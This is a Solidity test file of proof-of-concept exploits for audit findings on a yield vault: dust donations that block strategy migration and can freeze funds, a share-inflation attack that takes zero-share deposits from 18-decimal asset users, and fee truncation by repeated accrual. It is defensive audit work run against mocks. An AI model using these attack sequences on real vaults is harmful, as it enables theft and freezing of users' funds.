// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test, console} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {TidewaterVault} from "../src/TidewaterVault.sol";
import {LendingPoolStrategy} from "../src/strategies/LendingPoolStrategy.sol";
import {IStrategy} from "../src/interfaces/IStrategy.sol";
import {MockERC20} from "./mocks/MockERC20.sol";
import {MockLendingPool} from "./mocks/MockLendingPool.sol";

/// @notice PoCs for the findings in audit_findings.md. Every attacker action is done from an account with
///         no role on the vault (not owner, keeper, guardian or fee recipient).
contract AuditFindingsTest is Test {
    uint256 internal constant FEE = 1_000; // 10%, the production default

    address internal owner = makeAddr("owner");
    address internal keeper = makeAddr("keeper");
    address internal guardian = makeAddr("guardian");
    address internal treasury = makeAddr("treasury");
    address internal attacker = makeAddr("attacker");
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");
    address internal dave = makeAddr("dave");

    /*//////////////////////////////////////////////////////////////
                                 HELPERS
    //////////////////////////////////////////////////////////////*/

    struct Deployment {
        MockERC20 token;
        MockLendingPool pool;
        LendingPoolStrategy strategy;
        TidewaterVault vault;
    }

    /// @dev Production-like deployment, mirroring script/Deploy.s.sol + the keeper/guardian wiring.
    function _deploy(uint8 decimals_, uint256 aprBps) internal returns (Deployment memory d) {
        d.token = new MockERC20("Token", "TKN", decimals_);
        d.pool = new MockLendingPool();
        d.pool.setApr(address(d.token), aprBps);
        d.vault = new TidewaterVault(
            IERC20(address(d.token)), "Tidewater Token", "twTKN", owner, treasury, FEE, type(uint256).max
        );
        d.strategy = new LendingPoolStrategy(address(d.token), address(d.vault), d.pool);
        vm.startPrank(owner);
        d.vault.setStrategy(d.strategy);
        d.vault.setKeeper(keeper);
        d.vault.setGuardian(guardian);
        vm.stopPrank();
    }

    function _fund(Deployment memory d, address who, uint256 amount) internal {
        d.token.mint(who, amount);
        vm.prank(who);
        d.token.approve(address(d.vault), type(uint256).max);
    }

    function _deposit(Deployment memory d, address who, uint256 assets) internal returns (uint256 shares) {
        vm.prank(who);
        shares = d.vault.deposit(assets, who);
    }

    /// @dev Advances time and makes the pool hold the tokens backing the interest (borrowers repay).
    function _accrueInterest(Deployment memory d, uint256 elapsed) internal {
        uint256 before = d.pool.balanceOf(address(d.token), address(d.strategy));
        skip(elapsed);
        uint256 interest = d.pool.balanceOf(address(d.token), address(d.strategy)) - before;
        d.token.mint(address(d.pool), interest);
    }

    /*//////////////////////////////////////////////////////////////
     F-01  Anyone can block strategy migration / detachment forever by
           supplying dust to the lending pool on behalf of the old strategy
    //////////////////////////////////////////////////////////////*/

    function test_F01_dustDonationToStrategy_blocksSetStrategy() public {
        Deployment memory d = _deploy(6, 1_000); // USDC-like, 10% APR
        uint256 ONE = 1e6;

        // Normal operation: users deposit, keeper allocates, interest accrues for a while.
        _fund(d, alice, 500_000 * ONE);
        _fund(d, bob, 250_000 * ONE);
        _deposit(d, alice, 500_000 * ONE);
        _deposit(d, bob, 250_000 * ONE);
        vm.prank(keeper);
        d.vault.allocate(700_000 * ONE);
        _accrueInterest(d, 90 days);

        // The team decides to migrate to a new strategy (e.g. a better pool, or the current pool looks unsafe).
        LendingPoolStrategy next = new LendingPoolStrategy(address(d.token), address(d.vault), d.pool);

        // Step 1 of the documented flow: empty the current strategy.
        vm.prank(guardian);
        d.vault.deallocate(type(uint256).max);
        assertEq(d.strategy.totalAssets(), 0, "strategy fully emptied by deallocate(max)");

        // The attacker sees the Deallocated event (or the pending setStrategy tx) and supplies a few wei to
        // the pool on behalf of the old strategy. Supplying on behalf of any address is permissionless in
        // index-based money markets (Aave `supply(..., onBehalfOf, ...)`); transferring aTokens works too.
        d.token.mint(attacker, 1_000);
        uint256 attackerStart = d.token.balanceOf(attacker);
        vm.startPrank(attacker);
        d.token.approve(address(d.pool), type(uint256).max);
        d.pool.supply(address(d.token), 2, address(d.strategy));
        vm.stopPrank();
        assertGt(d.strategy.totalAssets(), 0, "old strategy is no longer empty");

        // Step 2: the owner's migration reverts. Detaching (setStrategy(0)) is blocked the same way.
        vm.startPrank(owner);
        vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
        d.vault.setStrategy(next);
        vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
        d.vault.setStrategy(IStrategy(address(0)));
        vm.stopPrank();

        // The team retries. Each retry is two transactions from two different roles (keeper/guardian
        // deallocates, owner multisig calls setStrategy), so the attacker re-donates in between every time.
        for (uint256 i; i < 10; ++i) {
            vm.prank(guardian);
            d.vault.deallocate(type(uint256).max);
            assertEq(d.strategy.totalAssets(), 0);

            vm.prank(attacker);
            d.pool.supply(address(d.token), 2, address(d.strategy));

            vm.prank(owner);
            vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
            d.vault.setStrategy(next);
        }

        // The vault is still stuck with the old strategy, and the attack cost 22 wei (+ gas).
        assertEq(address(d.vault.strategy()), address(d.strategy), "migration never happened");
        uint256 attackerSpent = attackerStart - d.token.balanceOf(attacker);
        assertEq(attackerSpent, 22, "attack cost: 2 wei per round");
        console.log("attacker cost per blocked migration attempt (wei):", attackerSpent / 11);
    }

    /// @dev Escalation of F-01: the escape hatch is gone exactly when it is needed. If the blocked old pool later
    ///      starts reverting on `balanceOf` (paused/upgraded/exploited pool), `totalAssets()` reverts and every
    ///      deposit, withdrawal and redemption reverts with it. The owner can't detach the strategy because
    ///      `setStrategy` calls the same reverting `totalAssets()`. All user funds sit idle in the vault, frozen.
    function test_F01_escalation_brokenOldPool_freezesAllIdleFunds() public {
        Deployment memory d = _deploy(6, 1_000);
        uint256 ONE = 1e6;

        _fund(d, alice, 100_000 * ONE);
        _deposit(d, alice, 100_000 * ONE);
        vm.prank(keeper);
        d.vault.allocate(100_000 * ONE);
        _accrueInterest(d, 30 days);

        // The pool looks unsafe. The guardian pulls everything back into the vault, so the funds are safe and idle.
        vm.prank(guardian);
        d.vault.deallocate(type(uint256).max);
        uint256 idle = d.token.balanceOf(address(d.vault));
        assertGt(idle, 100_000 * ONE);

        // Attacker front-runs / back-runs the detach with dust.
        d.token.mint(attacker, 10);
        vm.startPrank(attacker);
        d.token.approve(address(d.pool), type(uint256).max);
        d.pool.supply(address(d.token), 2, address(d.strategy));
        vm.stopPrank();

        vm.prank(owner);
        vm.expectRevert(TidewaterVault.StrategyNotEmpty.selector);
        d.vault.setStrategy(IStrategy(address(0)));

        // The old pool then breaks: its balanceOf starts reverting (paused / upgraded / exploited).
        vm.mockCallRevert(
            address(d.pool), abi.encodeWithSelector(MockLendingPool.balanceOf.selector), bytes("pool broken")
        );

        // Every user path and the owner's escape hatch revert. Alice's ~100k idle in the vault can't be reached.
        vm.startPrank(alice);
        vm.expectRevert(bytes("pool broken"));
        d.vault.redeem(1, alice, alice);
        vm.expectRevert(bytes("pool broken"));
        d.vault.withdraw(1, alice, alice);
        vm.stopPrank();

        vm.prank(owner);
        vm.expectRevert(bytes("pool broken"));
        d.vault.setStrategy(IStrategy(address(0)));

        // Control: without the attacker's dust, the owner would have detached the strategy before the pool broke
        // and Alice could exit in full.
        assertEq(d.token.balanceOf(address(d.vault)), idle, "funds are idle in the vault, but frozen");
    }

    /// @dev Control for F-01: without the attacker the documented migration works.
    function test_F01_control_migrationWorksWithoutAttacker() public {
        Deployment memory d = _deploy(6, 1_000);
        _fund(d, alice, 100_000e6);
        _deposit(d, alice, 100_000e6);
        vm.prank(keeper);
        d.vault.allocate(100_000e6);
        _accrueInterest(d, 30 days);

        LendingPoolStrategy next = new LendingPoolStrategy(address(d.token), address(d.vault), d.pool);
        vm.prank(guardian);
        d.vault.deallocate(type(uint256).max);
        vm.prank(owner);
        d.vault.setStrategy(next);
        assertEq(address(d.vault.strategy()), address(next));
    }

    /*//////////////////////////////////////////////////////////////
     F-02  18-decimal assets get decimalsOffset = 0: the inflation attack is
           back, deposits that round to 0 shares are accepted, and an attacker
           collects them
    //////////////////////////////////////////////////////////////*/

    /// @dev Multi-victim variant: profitable for the attacker.
    function test_F02_offsetZero_zeroShareDeposits_attackerProfits() public {
        Deployment memory d = _deploy(18, 1_000); // WETH / DAI-like asset
        assertEq(d.vault.decimals(), 18);

        // The vault is deployed and announced. The attacker is first in (or front-runs the first depositor).
        uint256 donation = 10 ether;
        _fund(d, attacker, donation + 1);
        uint256 attackerShares = _deposit(d, attacker, 1); // 1 wei -> 1 share (only 1 virtual share exists)
        assertEq(attackerShares, 1);
        vm.prank(attacker);
        d.token.transfer(address(d.vault), donation); // price per share is now ~5 ether

        // Ordinary users deposit through the vault. Each deposit is below totalAssets/2, so it rounds to 0 shares.
        // deposit() doesn't revert on 0 shares and ERC-4626 has no slippage parameter.
        address[4] memory victims = [alice, bob, carol, dave];
        uint256[4] memory amounts = [uint256(4 ether), 6 ether, 9 ether, 12 ether];
        uint256 victimTotal;
        for (uint256 i; i < 4; ++i) {
            _fund(d, victims[i], amounts[i]);
            assertEq(d.vault.previewDeposit(amounts[i]), 0);
            uint256 got = _deposit(d, victims[i], amounts[i]);
            assertEq(got, 0, "victim received zero shares");
            assertEq(d.token.balanceOf(victims[i]), 0, "victim's assets were taken");
            victimTotal += amounts[i];
        }

        // The attacker, holding 1 of the 2 (1 real + 1 virtual) shares, takes half of everything.
        vm.startPrank(attacker);
        uint256 out = d.vault.redeem(d.vault.balanceOf(attacker), attacker, attacker);
        vm.stopPrank();

        uint256 attackerCost = donation + 1;
        assertGt(out, attackerCost, "attack is profitable");
        console.log("victims lost (wei)      :", victimTotal);
        console.log("attacker profit (wei)   :", out - attackerCost);
        // No performance fee was charged on the donation: with supply = 1 the fee shares round down to 0.
        assertEq(d.vault.balanceOf(treasury), 0);
    }

    /// @dev Single-victim variant: not profitable, but the victim loses 2 wei for every 1 wei the attacker burns.
    function test_F02_offsetZero_singleVictim_griefing() public {
        Deployment memory d = _deploy(18, 1_000);
        uint256 donation = 20 ether;
        _fund(d, attacker, donation + 1);
        _deposit(d, attacker, 1);
        vm.prank(attacker);
        d.token.transfer(address(d.vault), donation);

        uint256 victimDeposit = 10 ether - 1; // just under totalAssets/2
        _fund(d, alice, victimDeposit);
        assertEq(_deposit(d, alice, victimDeposit), 0);

        vm.startPrank(attacker);
        uint256 out = d.vault.redeem(1, attacker, attacker);
        vm.stopPrank();

        uint256 attackerLoss = donation + 1 - out;
        uint256 victimLoss = victimDeposit; // the victim holds nothing
        assertApproxEqRel(victimLoss, 2 * attackerLoss, 0.001e18);
        console.log("attacker loss:", attackerLoss);
        console.log("victim loss  :", victimLoss);
    }

    /// @dev Control for F-02: the same attack against the 6-decimal (USDC) deployment is infeasible, because
    ///      the 1e12 virtual shares would require a donation ~1e12x the victim's deposit.
    function test_F02_control_usdcDeploymentIsSafe() public {
        Deployment memory d = _deploy(6, 1_000);
        uint256 donation = 10_000_000e6; // 10M USDC
        _fund(d, attacker, donation + 1);
        _deposit(d, attacker, 1);
        vm.prank(attacker);
        d.token.transfer(address(d.vault), donation);

        _fund(d, alice, 1e6); // even a 1 USDC deposit
        uint256 shares = _deposit(d, alice, 1e6);
        assertGt(shares, 0);
        assertApproxEqRel(d.vault.previewRedeem(shares), 1e6, 0.01e18);
    }

    /*//////////////////////////////////////////////////////////////
     F-03 (informational)  Fee truncation: frequent accrual zeroes the
           performance fee on small vaults
    //////////////////////////////////////////////////////////////*/

    /// @dev feeAssets = floor(yield * fee / BPS). With a 10% fee, any accrual with < 10 wei of yield charges 0
    ///      but still moves the checkpoint, so that yield is never charged. Anyone can call accrueFee().
    function test_F03_feeTruncation_pokingEveryBlockZeroesFee() public {
        Deployment memory d = _deploy(6, 1_000); // USDC, 10% APR
        _fund(d, alice, 1_000e6);
        _deposit(d, alice, 1_000e6); // 1,000 USDC vault
        vm.prank(keeper);
        d.vault.allocate(1_000e6);

        uint256 blocks = 1_800; // 1 hour of 2-second L2 blocks
        uint256 snap = vm.snapshotState();

        // Baseline: nobody pokes for an hour, then a single accrual.
        _accrueInterest(d, blocks * 2);
        d.vault.accrueFee();
        uint256 feeBaseline = d.vault.convertToAssets(d.vault.balanceOf(treasury));
        assertGt(feeBaseline, 0);

        vm.revertToState(snap);

        // Attacker calls accrueFee() every block: ~6 wei of yield per block -> 0 wei of fee per block.
        for (uint256 i; i < blocks; ++i) {
            _accrueInterest(d, 2);
            vm.prank(attacker);
            d.vault.accrueFee();
        }
        assertEq(d.vault.balanceOf(treasury), 0, "treasury received no fee for the whole hour");
        console.log("fee without poking (wei):", feeBaseline);
        console.log("fee with poking (wei)   : 0");
    }
}
